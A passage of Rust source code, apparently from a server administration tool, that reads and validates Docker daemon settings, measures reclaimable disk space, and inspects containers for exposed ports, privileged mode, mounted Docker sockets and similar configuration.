    let me = process_owner(&std::fs::read_to_string("/proc/self/status").unwrap_or_default()).map(|(uid, _)| uid);
    let is_ours = |pid: u32, uid: u32| {
        let cmdline = cmdline_of(pid);
        let snap = cmdline.iter().any(|w| w.contains("/var/snap/docker/"));
        match engine {
            Engine::Rootless => Some(uid) == me,
            Engine::Snap => uid == 0 && snap,
            _ => uid == 0 && !snap && on_the_usual_socket(&cmdline),
        }
    };
    dockerds().into_iter().find(|(pid, uid)| is_ours(*pid, *uid)).map(|(pid, _)| pid)
}

/// The options of the unit on disk and of the running process. Without a unit that starts dockerd itself (a script, no
/// systemd), what runs now is the best guess for the next start.
pub fn dockerd_of(unit: &[(String, String)], running: &[String], pid: Option<u32>) -> Dockerd {
    const RUNNING: &str = "the command line of the running dockerd";
    let tail = |words: &[(String, String)]| words.iter().skip(1).cloned().collect::<Vec<_>>();
    let live: Vec<(String, String)> = running.iter().map(|w| (w.clone(), RUNNING.to_string())).collect();
    let direct = unit.first().is_some_and(|(program, _)| program.rsplit('/').next() == Some("dockerd"));
    let words = if direct { tail(unit) } else { tail(&live) };
    let next = parse_flags(&words);
    let only_running = parse_flags(&tail(&live)).into_iter().filter(|f| !next.iter().any(|n| n.key == f.key)).collect();
    Dockerd { next, only_running, args: words.into_iter().map(|(w, _)| w).collect(), pid, known: direct || !running.is_empty() }
}

/// `/etc/init.d/docker` reads its options from this file. The systemd unit of Docker's own package does not, the one of
/// Debian's docker.io does (as an `EnvironmentFile`).
const DEFAULT_FILE: &str = "/etc/default/docker";

fn load_dockerd(engine: Engine) -> Dockerd {
    let pid = dockerd_pid(engine);
    let running = pid.map(cmdline_of).unwrap_or_default();
    let read = &sys::read_file_maybe_root;
    let unit = match engine {
        Engine::System if Path::new("/run/systemd/system").is_dir() => {
            unit_command(&util::exec("systemctl cat docker.service 2>/dev/null", false, false).1, read)
        }
        Engine::System if Path::new("/etc/init.d/docker").exists() => {
            // the script starts dockerd with $DOCKER_OPTS, like a unit with this line
            unit_command(&format!("EnvironmentFile={}\nExecStart=dockerd $DOCKER_OPTS\n", DEFAULT_FILE), read)
        }
        _ => Vec::new(),
    };
    dockerd_of(&unit, &running, pid)
}

/// Settings that both daemon.json and the command line of the next start have: dockerd stops with an error then
/// ("specified both as a flag and in the configuration file"), whatever the values are. `runtimes` may be in both.
pub fn conflicts<'a>(doc: Option<&Value>, next: &'a [DaemonFlag]) -> Vec<&'a DaemonFlag> {
    let mut out: Vec<&DaemonFlag> = Vec::new();
    for f in next.iter().filter(|f| f.key != "runtimes" && doc.is_some_and(|d| d.get(&f.key).is_some())) {
        if !out.iter().any(|o| o.key == f.key) {
            out.push(f);
        }
    }
    out
}

/// daemon.json with the options of the command line in it: what the daemon works with.
pub fn effective(doc: Option<&Value>, flags: &[DaemonFlag]) -> Option<Value> {
    if flags.is_empty() {
        return doc.cloned();
    }
    let mut root = doc.and_then(Value::as_object).cloned().unwrap_or_default();
    for f in flags {
        root.remove(&f.key);
    }
    let object = |v: &mut Value, key: &str| {
        if !v[key].is_object() {
            v[key] = Value::Object(Map::new());
        }
    };
    let mut out = Value::Object(root);
    for f in flags {
        match f.key.as_str() {
            "log-opts" => {
                if let Some((k, v)) = f.value.split_once('=') {
                    object(&mut out, "log-opts");
                    out["log-opts"][k] = Value::String(v.to_string());
                }
            }
            // --default-network-opt=bridge=com.docker.network.bridge.host_binding_ipv4=127.0.0.1
            "default-network-opts" => {
                if let Some((driver, (k, v))) = f.value.split_once('=').and_then(|(d, rest)| Some((d, rest.split_once('=')?))) {
                    object(&mut out, "default-network-opts");
                    object(&mut out["default-network-opts"], driver);
                    out["default-network-opts"][driver][k] = Value::String(v.to_string());
                }
            }
            "hosts" => match out["hosts"].as_array_mut() {
                Some(list) => list.push(Value::String(f.value.clone())),
                None => out["hosts"] = Value::Array(vec![Value::String(f.value.clone())]),
            },
            key if BOOL_FLAGS.contains(&f.name.as_str()) => {
                out[key] = Value::Bool(!matches!(f.value.to_ascii_lowercase().as_str(), "false" | "f" | "0"));
            }
            key => out[key] = Value::String(f.value.clone()),
        }
    }
    Some(out)
}

/// The text of daemon.json as dockerd takes it. From Docker 23 on an empty file means "no settings" (`null` too, and a
/// byte order mark is skipped); Docker 20.10 does not start with an empty one.
pub fn parse_daemon_json(text: &str, version: Option<(u32, u32)>) -> Result<Value, String> {
    let text = text.trim_start_matches('\u{feff}').trim();
    if text.is_empty() {
        return match version {
            Some(v) if v < DOCKER_23 => Err(format!("empty, which Docker {}.{} does not accept (write {{}} into it)", v.0, v.1)),
            _ => Ok(Value::Object(Map::new())),
        };
    }
    match serde_json::from_str::<Value>(text) {
        Ok(Value::Null) => Ok(Value::Object(Map::new())),
        Ok(v @ Value::Object(_)) => Ok(v),
        Ok(_) => Err("not a JSON object".to_string()),
        Err(e) => Err(format!("not valid JSON: {}", e)),
    }
}

/// What `dockerd --validate` says about a daemon.json together with the options dockerd is started with.
#[derive(Debug, Default, Clone, PartialEq, Eq)]
pub enum Verdict {
    /// Not asked, or no answer: Docker before 23 has no `--validate`.
    #[default]
    Unknown,
    Valid,
    Rejected(String),
}

pub fn parse_validate(out: &str) -> Verdict {
    if out.contains("configuration OK") {
        return Verdict::Valid;
    }
    let Some(last) = out.lines().map(str::trim).rfind(|l| !l.is_empty()) else {
        return Verdict::Unknown;
    };
    // no verdict about the file: an option Docker before 23 doesn't know, no dockerd, missing rights, or
    // `userland-proxy-path is not set` (this shell doesn't find docker-proxy; the daemon has a PATH of its own)
    let no_answer = ["--validate", "userland-proxy-path", "not found", "ermission denied"];
    if no_answer.iter().any(|t| out.contains(t)) {
        return Verdict::Unknown;
    }
    match last.split_once("unable to configure the Docker daemon with file ").and_then(|(_, rest)| rest.split_once(": ")) {
        Some((_, why)) => Verdict::Rejected(why.to_string()),
        None => Verdict::Rejected(last.to_string()),
    }
}

/// `dockerd --validate` for this file with these options. It reads the settings and ends: no root needed, nothing started.
fn validate_cmd(file: &str, args: &[String]) -> String {
    let mut words = args.iter().peekable();
    let mut cmd = format!("dockerd --validate --config-file {}", file);
    while let Some(word) = words.next() {
        // the file to check takes the place of the one in the unit
        match word.strip_prefix("--config-file") {
            Some("") => {
                words.next();
            }
            Some(_) => {}
            None => cmd.push_str(&format!(" {}", util::shell_single_quote(word))),
        }
    }
    cmd
}

/// Check the settings on disk; as root when the file is closed to this user.
fn validate_file(path: &str, args: &[String]) -> Verdict {
    let script = format!("{} 2>&1; exit 0", validate_cmd(&util::shell_single_quote(path), args));
    if std::fs::File::open(path).is_ok() {
        return parse_validate(&util::exec(&script, false, false).1);
    }
    sys::exec_root_noninteractive(&script).map_or(Verdict::Unknown, |o| parse_validate(&o))
}

/// Check settings that are not written yet.
fn validate_text(content: &str, args: &[String]) -> Verdict {
    let script = format!("t=$(mktemp) || exit 0; cat > \"$t\"; {} 2>&1; rm -f \"$t\"", validate_cmd("\"$t\"", args));
    parse_validate(&util::exec_stdin(&script, content, false, false).1)
}

/// Where the settings of the Docker that answers are, and what they say. Read once per run.
#[derive(Debug, Default, Clone)]
struct Settings {
    engine: Engine,
    path: String,
    dockerd: Dockerd,
    /// `None`: there is no such file.
    doc: Option<Value>,
    error: Option<String>,
}

impl Settings {
    fn effective(&self) -> Option<Value> {
        effective(self.doc.as_ref(), &self.dockerd.next)
    }
}

/// The version of the daemon, or of the dockerd that is installed when none runs.
fn docker_version() -> Option<(u32, u32)> {
    daemon_info().and_then(DaemonInfo::number).or_else(|| {
        let out = util::exec("dockerd --version 2>/dev/null", false, false).1;
        version_number(out.split_once("version ")?.1)
    })
}

/// The file exists? `None` when that can't be told: its folder is closed to this user and root isn't at hand.
fn file_exists(path: &str) -> Option<bool> {
    match Path::new(path).try_exists() {
        Ok(found) => Some(found),
        Err(_) => {
            let script = format!("test -e {} && echo yes || echo no", util::shell_single_quote(path));
            sys::exec_root_noninteractive(&script).map(|o| o.trim() == "yes")
        }
    }
}

fn settings() -> &'static Settings {
    static ONCE: OnceLock<Settings> = OnceLock::new();
    ONCE.get_or_init(|| {
        let engine = load_engine();
        let dockerd = load_dockerd(engine);
        let mut s = Settings { engine, path: config_path(engine, &dockerd), dockerd, ..Default::default() };
        if s.path.is_empty() {
            return s;
        }
        // "can't tell" must never read as "no file": update would then write a new one over it
        match file_exists(&s.path) {
            Some(false) => {}
            Some(true) => match sys::read_file_maybe_root(&s.path) {
                Some(text) if text.trim().is_empty() => match parse_daemon_json(&text, docker_version()) {
                    Ok(v) => s.doc = Some(v),
                    Err(e) => s.error = Some(e),
                },
                Some(text) => match parse_daemon_json(&text, None) {
                    Ok(v) => s.doc = Some(v),
                    Err(e) => s.error = Some(e),
                },
                None => s.error = Some(UNREADABLE.to_string()),
            },
            None => s.error = Some(UNREADABLE.to_string()),
        }
        s
    })
}

// ---------------------------------------------------------------------------------------------------------------------
// Disk usage (`docker system df`), shared with `sq linux disk`
// ---------------------------------------------------------------------------------------------------------------------

/// `docker system df` per type, except unused images (see `unused_image_bytes`). The types are kept apart because
/// a plain `docker system prune` removes less (only dangling images / build cache) than one with `-a`.
#[derive(Debug, Default, Clone, PartialEq, Eq)]
pub struct DockerUsage {
    pub total: u64,
    /// Space freed by removing the images no container uses (dangling and tagged): their layers that no other image
    /// shares. Not Docker's own "reclaimable" column, which older Docker versions overstate.
    pub images: u64,
    /// Writable layers of stopped containers.
    pub containers: u64,
    /// Build cache not in use.
    pub build_cache: u64,
    /// Volumes no container uses: holds data, so sq only reports it and never deletes it.
    pub volumes: u64,
    /// `sudo docker system prune -a -f`, for the Docker these sizes are from: stopped containers, unused networks, every
    /// image no container uses, all build cache. Volumes are kept.
    pub prune: String,
    /// Another Docker, which is not in here and which `prune` does not touch.
    pub other: Option<String>,
}

impl DockerUsage {
    /// What `prune` frees (at least: images of the stopped containers it removes go too).
    pub fn prunable(&self) -> u64 {
        self.images + self.containers + self.build_cache
    }

    /// `unused images 3.5G, build cache 200.0M` (non-zero parts only).
    pub fn prunable_parts(&self) -> String {
        [("unused images", self.images), ("stopped containers", self.containers), ("build cache", self.build_cache)]
            .iter()
            .filter(|(_, v)| *v > 0)
            .map(|(k, v)| format!("{} {}", k, sys::format_size(*v)))
            .collect::<Vec<_>>()
            .join(", ")
    }
}

/// Docker prints decimal sizes: `0B`, `12.3kB`, `512MB`, `1.234GB`.
pub fn parse_docker_size(raw: &str) -> Option<u64> {
    let s = raw.trim();
    let idx = s.find(|c: char| !(c.is_ascii_digit() || c == '.')).unwrap_or(s.len());
    let num: f64 = s[..idx].parse().ok()?;
    let mult = match s[idx..].trim().to_ascii_lowercase().as_str() {
        "b" | "" => 1.0,
        "kb" => 1e3,
        "mb" => 1e6,
        "gb" => 1e9,
        "tb" => 1e12,
        _ => return None,
    };
    Some((num * mult).round() as u64)
}

/// Parse `docker system df --format '{{.Type}}\t{{.Size}}\t{{.Reclaimable}}'` lines (`Images\t1.2GB\t300MB (25%)`).
pub fn parse_system_df(out: &str) -> DockerUsage {
    let mut u = DockerUsage::default();
    for line in out.lines() {
        let mut cols = line.split('\t');
        let (Some(kind), Some(size), Some(recl)) = (cols.next(), cols.next(), cols.next()) else {
            continue;
        };
        u.total += parse_docker_size(size).unwrap_or(0);
        let recl = parse_docker_size(recl.split(" (").next().unwrap_or("")).unwrap_or(0);
        match kind.trim().to_ascii_lowercase().as_str() {
            "images" => u.images += recl,
            "containers" => u.containers += recl,
            "build cache" => u.build_cache += recl,
            "local volumes" => u.volumes += recl,
            _ => {}
        }
    }
    u
}

/// What removing the images no container uses frees, from `docker system df -v --format '{{json .}}'`: the sum of
/// their unique sizes. Docker < 29 reports as "reclaimable" every layer shared between images (a common base such
/// as debian or alpine), even when only images in use share it: `docker system prune -a` then frees 0B while
/// `docker system df` keeps showing GBs. A layer shared only by unused images is freed too but not counted here,
/// so this is a lower bound: it never promises space a prune can't free. Unknown counts or sizes count as in use.
pub fn unused_image_bytes(verbose_json: &str) -> u64 {
    let Ok(v) = serde_json::from_str::<Value>(verbose_json.trim()) else {
        return 0;
    };
    let field = |img: &Value, key: &str| img.get(key).and_then(Value::as_str).unwrap_or("").to_string();
    v.get("Images")
        .and_then(Value::as_array)
        .map(|images| {
            images
                .iter()
                .filter(|img| field(img, "Containers").trim() == "0")
                .filter_map(|img| parse_docker_size(&field(img, "UniqueSize")))
                .sum()
        })
        .unwrap_or(0)
}

pub fn usage() -> Option<DockerUsage> {
    // the quick question first: a Docker that hangs is not worth the long wait
    daemon_info()?;
    let df = |args: &str| ask(&format!("system df {}", args), PATIENCE_DF, false, &|_| true);
    let mut u = parse_system_df(&df("--format '{{.Type}}\t{{.Size}}\t{{.Reclaimable}}'")?);
    u.images = df("-v --format '{{json .}}'").map(|o| unused_image_bytes(&o)).unwrap_or(0);
    // the podman of this account and that of root share the command, and nothing else
    let engine = if rootless_podman(daemon_info()) { Engine::Rootless } else { settings().engine };
    u.prune = engine.prune();
    u.other = match elsewhere() {
        Some(place) => Some(format!("the Docker your docker command leads to ({})", place)),
        None => system_too().then(|| format!("{} (for that, run sq as root)", other_engine(settings().engine))),
    };
    Some(u)
}

// ---------------------------------------------------------------------------------------------------------------------
// daemon.json & containers
// ---------------------------------------------------------------------------------------------------------------------

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct LogConfig {
    pub driver: String,
    pub max_size: Option<String>,
    pub max_file: Option<String>,
    /// The files that were rotated away are packed: the driver `local` does that unless it is told not to.
    pub compress: bool,
}

/// Effective daemon logging defaults from daemon.json (json-file when unset).
pub fn log_config(doc: Option<&Value>) -> LogConfig {
    let driver = doc.and_then(|d| d.get("log-driver")).and_then(Value::as_str).unwrap_or("json-file").to_string();
    let opt = |k: &str| doc.and_then(|d| d.get("log-opts")).and_then(|o| o.get(k)).and_then(Value::as_str).map(String::from);
    let compress = opt("compress").map_or(driver == "local", |v| matches!(v.as_str(), "1" | "t" | "T" | "true" | "TRUE" | "True"));
    LogConfig { driver, max_size: opt("max-size"), max_file: opt("max-file"), compress }
}

impl LogConfig {
    /// What counts where nothing is set: `local` rotates by itself, json-file never does.
    fn size(&self) -> &str {
        self.max_size.as_deref().unwrap_or(if self.driver == "local" { "20m" } else { "unlimited" })
    }

    fn files(&self) -> &str {
        self.max_file.as_deref().unwrap_or(if self.driver == "local" { "5" } else { "1" })
    }

    /// Fewer files than these keep every new container from starting: "compression cannot be enabled when max file count is
    /// 1". Docker checks that only then, not when it reads daemon.json.
    fn fewest_files(&self) -> u32 {
        if self.compress { 2 } else { 1 }
    }
}

/// daemon.json with `log-opts.max-size` / `max-file` set (docker requires string values); other keys are kept.
pub fn merge_log_opts(doc: Option<&Value>, max_size: &str, max_file: &str) -> Result<Value, String> {
    let mut root = match doc {
        Some(Value::Object(m)) => m.clone(),
        Some(_) => return Err(format!("{} is not a JSON object", DAEMON_JSON)),
        None => Map::new(),
    };
    let mut opts = match root.get("log-opts") {
        Some(Value::Object(m)) => m.clone(),
        Some(_) => return Err("\"log-opts\" in daemon.json is not an object".to_string()),
        None => Map::new(),
    };
    opts.insert("max-size".to_string(), Value::String(max_size.to_ascii_lowercase()));
    opts.insert("max-file".to_string(), Value::String(max_file.to_string()));
    root.insert("log-opts".to_string(), Value::Object(opts));
    Ok(Value::Object(root))
}

/// Set (`local`) or drop (`all`) daemon.json's default bind address: `"ip"` for the default bridge (`docker run`) and,
/// with `networks` (Docker 24+), the same default for bridge networks created from now on (compose projects).
/// A network default that isn't loopback was put there on purpose and is left alone.
pub fn set_default_bind(doc: &mut Value, bind: &str, networks: bool) {
    let Value::Object(m) = doc else {
        return;
    };
    if bind == "local" {
        m.insert("ip".to_string(), Value::String(LOCAL_BIND.to_string()));
    } else {
        m.remove("ip");
    }
    if !networks || !matches!(m.get("default-network-opts"), None | Some(Value::Object(_))) {
        return;
    }
    let opts = m.entry("default-network-opts").or_insert_with(|| Value::Object(Map::new()));
    let Value::Object(opts) = opts else {
        return;
    };
    if !matches!(opts.get("bridge"), None | Some(Value::Object(_))) {
        return;
    }
    let bridge = opts.entry("bridge").or_insert_with(|| Value::Object(Map::new()));
    if let Value::Object(bridge) = bridge {
        let deliberate = bridge.get(NET_BIND_OPT).and_then(Value::as_str).is_some_and(|ip| reach(ip) != Reach::Local);
        if bind == "local" && !deliberate {
            bridge.insert(NET_BIND_OPT.to_string(), Value::String(LOCAL_BIND.to_string()));
        } else if bind != "local" && !deliberate {
            bridge.remove(NET_BIND_OPT);
        }
    }
    if opts.get("bridge").and_then(Value::as_object).is_some_and(Map::is_empty) {
        opts.remove("bridge");
    }
    if opts.is_empty() {
        m.remove("default-network-opts");
    }
}

/// What daemon.json makes of a port published without an address.
#[derive(Debug, Default, Clone, Copy, PartialEq, Eq)]
pub struct BindDefaults {
    /// `"ip"` is loopback: `docker run -p 8080:80` (the default bridge) binds this host only.
    pub bridge: bool,
    /// `default-network-opts` gives bridge networks created from now on a loopback default (compose projects).
    pub networks: bool,
}

pub fn bind_defaults(doc: Option<&Value>) -> BindDefaults {
    let local = |v: Option<&Value>| v.and_then(Value::as_str).is_some_and(|ip| reach(ip) == Reach::Local);
    BindDefaults {
        bridge: local(doc.and_then(|d| d.get("ip"))),
        networks: local(doc.and_then(|d| d.pointer("/default-network-opts/bridge")).and_then(|b| b.get(NET_BIND_OPT))),
    }
}

pub fn render_json(doc: &Value) -> String {
    format!("{}\n", serde_json::to_string_pretty(doc).unwrap_or_else(|_| "{}".to_string()))
}

/// A published port as Docker bound it (`NetworkSettings.Ports`).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PortBinding {
    /// `0.0.0.0`, `::`, `127.0.0.1`, a specific address.
    pub host_ip: String,
    pub host_port: u16,
    pub container_port: u16,
    pub proto: String,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Reach {
    /// All interfaces (`0.0.0.0` / `::`) or a public address of this server: the internet, unless a cloud firewall
    /// blocks it.
    Everyone,
    /// A private address (local network, VPN, a Docker network): see `Network`.
    Address,
    /// Loopback: this host only.
    Local,
}

fn bare_ip(ip: &str) -> &str {
    ip.trim_matches(['[', ']'])
}

pub fn reach(host_ip: &str) -> Reach {
    let ip = bare_ip(host_ip);
    match ip {
        "" | "0.0.0.0" | "::" | "*" => Reach::Everyone,
        _ if ip.starts_with("127.") || ip == "::1" || ip == "localhost" => Reach::Local,
        _ if ip.parse::<std::net::IpAddr>().is_ok() && !sys::is_private_address(ip) => Reach::Everyone,
        _ => Reach::Address,
    }
}

/// What a private address of this server is connected to.
#[derive(Debug, Default, Clone, Copy, PartialEq, Eq)]
pub enum Network {
    /// The network the server is in.
    #[default]
    Lan,
    /// A VPN such as Tailscale or WireGuard.
    Vpn,
    /// A bridge of Docker itself: containers and this server.
    Docker,
    /// The address this cloud maps the server's public address to, if it has one: open to the internet as well.
    Cloud(&'static str),
}

impl Network {
    fn label(self) -> &'static str {
        match self {
            Network::Lan => "local network",
            Network::Vpn => "VPN",
            Network::Docker => "Docker's own network",
            Network::Cloud(_) => "local network, and the internet if the cloud maps a public address to it",
        }
    }
}

/// Clouds whose servers don't see their public address: the network translates it (NAT) to the private one of the
/// interface. From what the firmware says (/sys/class/dmi/id): `sys_vendor`, `product_name`, `product_version`,
/// `chassis_asset_tag`.
pub fn cloud_name(vendor: &str, product: &str, version: &str, asset: &str) -> Option<&'static str> {
    let any = |word: &str| [vendor, product].iter().any(|v| v.contains(word));
    let clouds = [
        (vendor == "Google" || product == "Google Compute Engine", "Google Cloud"),
        (vendor == "Amazon EC2" || version.contains("amazon"), "AWS"),
        // Hyper-V has the same vendor everywhere, only Azure has this tag
        (asset == "7783-7084-3265-9085-8269-3286-77", "Azure"),
        (asset == "OracleCloud.com", "Oracle Cloud"),
        (any("Alibaba"), "Alibaba Cloud"),
        (any("Tencent"), "Tencent Cloud"),
        (any("Scaleway"), "Scaleway"),
        (any("OpenStack"), "OpenStack"),
    ];
    clouds.iter().find(|(is, _)| *is).map(|(_, name)| *name)
}

/// Which network a private address of this server belongs to: `addrs` is `ip -o addr show`, `routes` is
/// `ip -o route show default`.
pub fn network_of(ip: &str, addrs: &str, routes: &str, cloud: Option<&'static str>) -> Network {
    let mut mine = "";
    let mut public_v4 = false;
    for line in addrs.lines() {
        let words: Vec<&str> = line.split_whitespace().collect();
        let [_, iface, "inet" | "inet6", addr, ..] = words.as_slice() else {
            continue;
        };
        let addr = addr.split('/').next().unwrap_or(addr);
        if addr == bare_ip(ip) {
            mine = iface.trim_end_matches(':');
        }
        public_v4 |= addr.parse::<std::net::Ipv4Addr>().is_ok() && !sys::is_private_address(addr);
    }
    let named = |names: &[&str]| names.iter().any(|n| mine.starts_with(n));
    if named(&["docker", "br-", "veth", "podman", "cni"]) {
        return Network::Docker;
    }
    if named(&["tailscale", "wg", "tun", "tap", "zt", "wt", "nebula", "ppp"]) {
        return Network::Vpn;
    }
    let uplink = routes.split_whitespace().skip_while(|w| *w != "dev").nth(1).unwrap_or("");
    match cloud {
        Some(name) if !mine.is_empty() && mine == uplink && !public_v4 => Network::Cloud(name),
        _ => Network::Lan,
    }
}

/// `postgres` for 5432, … (checked on the container side first: `15432:5432` is still postgres). The host port only
/// counts for a program whose own port says nothing: what listens on 80 is a website, also as `8086:80`.
pub fn internal_service(container_port: u16, host_port: u16) -> Option<&'static str> {
    let find = |p: u16| INTERNAL_PORTS.iter().find(|(port, _)| *port == p).map(|(_, name)| *name);
    let web = matches!(container_port, 80 | 443 | 3000 | 8000 | 8080 | 8443);
    find(container_port).or_else(|| if web { None } else { find(host_port) })
}

/// A folder, a file or a volume a container has mounted.
#[derive(Debug, Default, Clone, PartialEq, Eq)]
pub struct Mount {
    /// `volume`, `bind` (a folder or file of this server), `tmpfs`, …
    pub kind: String,
    /// The folder or file on this server.
    pub source: String,
    /// Where the container sees it.
    pub target: String,
    pub rw: bool,
    /// Name of a volume.
    pub name: String,
    /// A volume nobody gave a name: Docker made it because the image asks for one (or `-v /data`). It belongs to this
    /// one container: another one starts with an empty volume, unless it is told to use this one.
    pub unnamed: bool,
}

/// `Mounts` of `docker inspect`. A volume without a name has 64 hex digits as its name; when that name was given on
/// purpose (`-v 3f2a…:/data`, `external: true` in a compose file) it is in `HostConfig.Binds`. Compose writes the ones
/// it takes over from the old container into `HostConfig.Mounts`: they are still without a name in the compose file.
fn parse_mounts(c: &Value, compose: bool) -> Vec<Mount> {
    let text = clean;
    let hc = &c["HostConfig"];
    let given = |name: &str| {
        let bound = hc["Binds"].as_array().into_iter().flatten().any(|b| text(b).split(':').next() == Some(name));
        bound || (!compose && hc["Mounts"].as_array().into_iter().flatten().any(|m| text(&m["Source"]) == name))
    };
    let mut out: Vec<Mount> = c["Mounts"]
        .as_array()
        .into_iter()
        .flatten()
        .map(|m| {
            let (kind, name) = (text(&m["Type"]), text(&m["Name"]));
            let made_up = name.len() == 64 && name.chars().all(|c| c.is_ascii_hexdigit());
            Mount {
                unnamed: kind == "volume" && made_up && !given(&name),
                source: text(&m["Source"]),
                target: text(&m["Destination"]),
                rw: m["RW"].as_bool().unwrap_or(true),
                kind,
                name,
            }
        })
        .collect();
    // `--tmpfs /data` is not among the mounts, only `--mount type=tmpfs` is
    for target in hc["Tmpfs"].as_object().into_iter().flat_map(Map::keys).map(|t| util::printable(t, 4_096)) {
        if !out.iter().any(|m| m.target == target) {
            out.push(Mount { kind: "tmpfs".to_string(), target, rw: true, ..Default::default() });
        }
    }
    out.sort_by(|a, b| a.target.cmp(&b.target));
    out
}

#[derive(Debug, Default, Clone, PartialEq, Eq)]
pub struct Container {
    pub id: String,
    pub name: String,
    pub running: bool,
    /// `running`, `paused`, `exited`, `restarting`, …
    pub status: String,
    /// `--memory` / compose `mem_limit` in bytes; 0 = no limit.
    pub memory_limit: u64,
    /// Restart policy: `no`, `always`, `unless-stopped`, `on-failure`.
    pub restart: String,
    /// `--rm`: Docker deletes the container, and its volumes without a name, as soon as it stops.
    pub auto_remove: bool,
    pub driver: String,
    pub max_size: Option<String>,
    pub path: String,
    pub bytes: Option<u64>,
    /// Live bindings (running containers only), sorted by port.
    pub ports: Vec<PortBinding>,
    /// Host ports published without an address (`-p 8080:80`): they follow daemon.json `"ip"` at the next start.
    pub default_bound: Vec<u16>,
    /// The networks behind the private addresses in `ports` (filled in by `inspect_containers`).
    pub networks: Vec<(String, Network)>,
    pub privileged: bool,
    /// Added capabilities (`--cap-add`), without the `CAP_` in front: `SYS_ADMIN`, `ALL`.
    pub caps: Vec<String>,
    pub host_network: bool,
    /// `HostConfig.NetworkMode`: `bridge` / `default` (Docker's own bridge, docker0), the name of a network (every
    /// compose project has one), `host`, `none`, `container:<id>`.
    pub network: String,
    pub host_pid: bool,
    /// The Docker socket is mounted: whoever controls the container is root on the host.
    pub docker_sock: bool,
    /// Sorted by the path in the container.
    pub mounts: Vec<Mount>,
    /// `Config.User`: empty, `root`, `1000:1000`, …
    pub user: String,
    /// The main process as this server sees it: its process id (0: not running), and whose it is (`None`: not looked
    /// up). A user namespace turns root in the container into an ordinary user out here.
    pub pid: u32,
    pub uid: Option<u32>,
    /// Started by hand and still attached (`docker run -it`), or a `docker compose run`: not a service.
    pub one_off: bool,
    /// (compose file(s), service) from the compose labels.
    pub compose: Option<(String, String)>,
    /// The folder of the compose project.
    pub project_dir: String,
    /// Its name (`-p`), and the files given with `--env-file`, separated by commas.
    pub project: String,
    pub env_files: String,
    /// `docker compose` without `-f` takes other files in that folder than the ones the project was started with (filled
    /// in by `load_inspected`).
    pub other_files: bool,
    /// That folder is not on this server: Portainer runs compose in a container of its own, a CI job or a developer on
    /// another machine (filled in by `load_inspected`).
    pub project_away: bool,
    /// Compose is the program `docker-compose` here, not the plugin `docker compose` (`load_inspected` looks which there
    /// are).
    pub standalone: bool,
    /// The networks it is attached to: (name, its address there).
    pub attached: Vec<(String, String)>,
    /// The ones among them that give it an address of its own in the server's network, like a machine next to it:
    /// `192.168.1.50 (macvlan lan)` (filled in by `inspect_containers`).
    pub own_address: Vec<String>,
    /// The Swarm service it is a task of; `?` for a port of Swarm whose service only a manager knows.
    pub service: String,
    /// Not a container but the ports a Swarm service has on every node (see `parse_services`).
    pub ingress: bool,
    /// Kubernetes runs it.
    pub pod: bool,
    /// The `sq-firewall-exception` label: host ports public on purpose (`5244,8080`, `all`).
    pub exception_label: Option<String>,
    /// The service's `ports:` entries in its compose file(s).
    pub compose_ports: Vec<ComposePort>,
    /// Its compose file says how to build the image here (`build:`). `None`: the file is not here, or it leaves that to
    /// another one.
    pub compose_builds: Option<bool>,
    /// `Config.Image`: the image as it was named when the container was created (`postgres:16`, `ghcr.io/x/app:1.2`).
    pub image: String,
    /// `Image`: the id of the image the container runs (`sha256:…`).
    pub image_id: String,
    /// When that image was built (Unix time); `None`: not known (built without a date, or the image list is closed).
    pub image_built: Option<i64>,
    /// A newer image holds the same name by now, pulled or built (its build time): the container still runs the old one.
    pub image_newer: Option<i64>,
    /// No registry knows it: it was built on this server, or loaded from a file.
    pub image_local: bool,
    /// The version that the image of a database says it holds: `17` (PostgreSQL), `8.4.3`. Empty: it doesn't say.
    pub db_version: String,
    /// `PGDATA`: where a PostgreSQL image keeps its data. Of the other variables only `databases` are read: there can be
    /// passwords in them.
    pub pgdata: String,
    /// `POSTGRES_DB`, `MYSQL_DATABASE`: the name of the database that the image has made at its first start.
    pub databases: Vec<String>,
    /// The program it runs and its first argument (`docker-entrypoint.sh`, `postgres`).
    pub command: Vec<String>,
    /// All of its command line. There may be a password in it: searched for programs, never shown.
    pub cmdline: Vec<String>,
    /// Podman runs it, not Docker.
    pub podman: bool,
    /// `RestartCount`: restarts by the restart policy since the container was last started by hand.
    pub restart_count: u64,
    /// `State.ExitCode` of the last run.
    pub exit_code: i64,
    /// The kernel killed it for lack of memory.
    pub oom_killed: bool,
    /// `State.Error`: why Docker could not start it.
    pub error: String,
    /// Unix time.
    pub created: Option<i64>,
    /// `State.StartedAt` / `State.FinishedAt` as Unix time (`None`: never).
    pub started: Option<i64>,
    pub finished: Option<i64>,
    /// `State.Health.Status`: `healthy`, `unhealthy`, `starting`; empty without a health check.
    pub health: String,
    /// `AppArmorProfile`: `docker-default`, a profile of your own, `unconfined`; empty when Docker doesn't use AppArmor.
    pub apparmor: String,
}

/// The service name of a Swarm port that only a manager could name.
const UNKNOWN_SERVICE: &str = "?";

impl Container {
    /// On Docker's default bridge (`docker run` without `--network`): its ports without an address follow daemon.json
    /// `"ip"` at the next start. On any other network they follow that network's own option, fixed when it was created.
    pub fn default_bridge(&self) -> bool {
        matches!(self.network.as_str(), "" | "bridge" | "default")
    }

    /// Ports published to everyone (on all interfaces, or on a public address of this server), one per `port/proto`:
    /// Docker binds `0.0.0.0` and `::` separately.
    pub fn exposed(&self) -> Vec<&PortBinding> {
        self.reachable(Reach::Everyone)
    }

    fn reachable(&self, by: Reach) -> Vec<&PortBinding> {
        let mut out: Vec<&PortBinding> = Vec::new();
        for p in self.ports.iter().filter(|p| reach(&p.host_ip) == by) {
            if !out.iter().any(|o| o.host_port == p.host_port && o.proto == p.proto) {
                out.push(p);
            }
        }
        out
    }

    /// The network behind a private address it publishes a port on.
    pub fn network_at(&self, ip: &str) -> Network {
        self.networks.iter().find(|(a, _)| a == ip).map(|(_, n)| *n).unwrap_or_default()
    }

    /// `container web`; for a Swarm task its service: every update gives the container a new name.
    pub fn who(&self) -> String {
        match self.service.as_str() {
            "" => format!("container {}", self.name),
            UNKNOWN_SERVICE => "a Swarm service".to_string(),
            service => format!("Swarm service {}", service),
        }
    }

    /// Its name in the key of a finding: the same after an update.
    pub fn key_name(&self) -> &str {
        match self.service.as_str() {
            "" => &self.name,
            UNKNOWN_SERVICE => "swarm",
            service => service,
        }
    }

